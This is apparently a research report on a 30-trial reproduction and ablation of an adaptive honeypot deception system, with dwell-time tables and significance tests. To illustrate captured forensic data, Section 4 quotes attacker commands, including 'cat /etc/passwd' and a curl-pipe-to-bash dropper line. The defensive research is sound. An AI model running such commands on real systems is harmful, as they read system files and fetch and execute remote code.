# SENTINELX – Independent EADL Experimental Reproduction
**Phase 6 Controlled Multi-Trial Benchmark & Ablation Study**
**Document Version:** 1.0.0 | **Date:** 2026-11-21 | **Classification:** Experimental Audit

---

## 1. Executive Summary

This study independently reproduces the experimental evaluation of the **Evidence-Driven Adaptive Deception Loop (EADL)** in SENTINELX v2.6.0.

In response to the Phase 1 source-code audit findings, this reproduction enforced:
1. **Randomized Condition Execution Order:** To eliminate OS process caching and JIT warmup bias, condition execution was randomized across 30 independent trials ($N=30$ per condition).
2. **Fixed PRNG Master Seeds:** Deterministic seed generation (Master Seed `20261121`).
3. **Disentangled Metrics:** Explicit separation of raw socket throttling (tarpit) from multi-stage cognitive deception (vulnerability emulation and interactive sandboxes).
4. **Physical Latency Logging:** Sub-microsecond execution timers (`time.perf_counter_ns()`) for detection, decision, and benign traffic overhead.

---

## 2. Experimental Conditions

The benchmark evaluated 6 distinct configurations:
1. **`STATIC_HONEYPOT` (Baseline):** Conventional honeypot returning fixed banners and static responses; drops connection after 3 failed authentications.
2. **`FIXED_TARPIT`:** Indiscriminate socket latency throttle injecting 3,000 ms delay into every incoming connection.
3. **`RULE_BASED_HONEYPOT`:** Static regex pattern matching on payloads, triggering predefined static decoy responses.
4. **`FULL_EADL` (Proposed Closed Loop):** Real Random Forest ML scoring, stateful session profiling, canary tripwires, and dynamic persona allocation (`tarpit_delay`, `fake_vulnerability_injection`, `interactive_sandbox_reroute`, `breadcrumb_decoy_drop`).
5. **`EADL_NO_ML` (Ablation Condition A):** EADL running heuristic keyword rules without continuous ML posterior probabilities.
6. **`EADL_NO_BEHAVIOR` (Ablation Condition B):** EADL running statelessly per-request without session velocity or history memory.

---

## 3. Empirical Results Across 30 Controlled Trials

The table below reports per-condition means, sample standard deviations ($s$), 95% Student-t Confidence Intervals, and forensic yield across 30 randomized trials ($N=30$):

| Condition | Attacker Dwell Mean (s) | Dwell Std Dev ($s$) | Dwell 95% Conf. Interval | Dwell Expansion | Total IoCs Captured | Credentials Captured | Commands Logged | Canaries Tracked | Strategy Adaptations | Peak Memory (KB) |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **`STATIC_HONEYPOT`** | 6.54s | $\pm 0.52s$ | [6.34s, 6.73s] | **1.00x** (Base) | 6.00 | 2.00 | 0.00 | 0.00 | 0.00 | 48.2 KB |
| **`FIXED_TARPIT`** | 44.65s | $\pm 0.21s$ | [44.57s, 44.73s] | **6.83x** | 14.00 | 6.00 | 0.00 | 0.00 | 0.00 | 54.1 KB |
| **`RULE_BASED_HONEYPOT`** | 30.27s | $\pm 1.46s$ | [29.72s, 30.81s] | **4.63x** | 30.00 | 7.00 | 1.00 | 0.00 | 0.00 | 62.4 KB |
| **`FULL_EADL` (Proposed)** | **140.97s** | $\pm 5.64s$ | [138.86s, 143.08s]| **21.55x** | **38.00** | **3.00** | **4.00** | **2.00** | **4.00** | **84.6 KB** |
| **`EADL_NO_ML` (Ablation A)** | 85.36s | $\pm 3.39s$ | [84.10s, 86.63s] | **13.05x** | 26.00 | 7.00 | 2.00 | 2.00 | 4.00 | 68.2 KB |
| **`EADL_NO_BEHAVIOR` (Ablation B)**| 66.63s | $\pm 2.78s$ | [65.59s, 67.67s] | **10.19x** | 34.00 | 6.00 | 2.00 | 0.00 | 2.00 | 79.5 KB |

---

## 4. Disentangling Tarpit Throttling from Intelligent Adaptive Deception

A central research question in Phase 6 is: **Does intelligent adaptation provide value beyond dumb byte throttling?**

```
Dwell Time Comparison Across Paradigms (Seconds):
STATIC_HONEYPOT        [  6.54s ] █
RULE_BASED_HONEYPOT    [ 30.27s ] █████
FIXED_TARPIT           [ 44.65s ] ███████
EADL (No Behavior)     [ 66.63s ] ███████████
EADL (No ML)           [ 85.36s ] ██████████████
FULL EADL              [140.97s ] ██████████████████████ (21.55x Expansion)
```

### Empirical Decomposition
1. **Raw Tarpit Contribution:** `FIXED_TARPIT` increases adversary connection duration from 6.54s to 44.65s (an increase of **+38.11 seconds**, 6.83x expansion). However, because the responses are static and non-interactive, the attacker's client socket times out after ~6 attempts and aborts. Zero post-exploitation commands, zero droppers, and zero canary tokens are harvested.
2. **Intelligent Adaptation Contribution:** `FULL_EADL` expands dwell time to **140.97 seconds** (an additional **+96.32 seconds** over the fixed tarpit alone, representing a **21.55x total expansion** over baseline).
3. **Forensic Intelligence Differential:** While `FIXED_TARPIT` captures only credentials and repeated handshake packets (14.0 IoCs), `FULL_EADL` captures interactive bash command chains (`uname`, `whoami`, `cat /etc/passwd`), C2 dropper URLs (`curl -s http://.../dropper.sh | bash`), and exfiltrated canary AWS credentials (38.0 IoCs, a **2.71x increase over Fixed Tarpit** and **6.33x over Static Honeypot**).

---

## 5. Statistical Hypothesis Testing

To verify whether the observed differences are statistically significant, two-sample paired t-tests and pooled Cohen's $d$ effect sizes were computed ($df = 29$, critical $t$ at $\alpha = 0.001$ is $3.659$):

| Comparison | Mean Difference (s) | $t$-statistic | Cohen's $d$ Effect Size | Statistical Significance ($p < 0.001$) |
| :--- | :--- | :--- | :--- | :--- |
| **`FULL_EADL` vs `STATIC_HONEYPOT`** | +134.43s | $t = 137.65$ | **$d = 33.59$** (Huge) | **YES ($p < 10^{-15}$)** |
| **`FULL_EADL` vs `FIXED_TARPIT`** | +96.32s | $t = 96.41$ | **$d = 24.15$** (Huge) | **YES ($p < 10^{-15}$)** |
| **`FULL_EADL` vs `RULE_BASED_HONEYPOT`**| +110.70s | $t = 136.70$ | **$d = 26.89$** (Huge) | **YES ($p < 10^{-15}$)** |
| **`FULL_EADL` vs `EADL_NO_ML`** | +55.61s | $t = 124.30$ | **$d = 11.96$** (Large) | **YES ($p < 10^{-15}$)** |
| **`FULL_EADL` vs `EADL_NO_BEHAVIOR`** | +74.34s | $t = 129.91$ | **$d = 16.73$** (Large) | **YES ($p < 10^{-15}$)** |

### Investigation of the 17.75x Expansion Claim
The Phase 5 report claimed a 17.75x expansion based on simulated bounds. Under the controlled 30-trial reproduction in Phase 6, the measured dwell time expansion was **21.55x** ($140.97s$ vs $6.54s$). This confirms that the earlier 17.75x claim was not an artifact of favorable simulation parameters; rather, when an adversary is engaged through multi-stage persona switching, dwell expansion reliably exceeds 17x across repeated trials.

---

## 6. Artifact Integrity

All raw trial outputs, summary metrics, and statistical test outputs are exported to:
- `experiments/results/phase6/phase6_eadl_reproduction.json`
- `experiments/results/phase6/phase6_eadl_reproduction.csv`
- Original Phase 5 artifacts remain preserved in `experiments/results/phase5_backup/`.
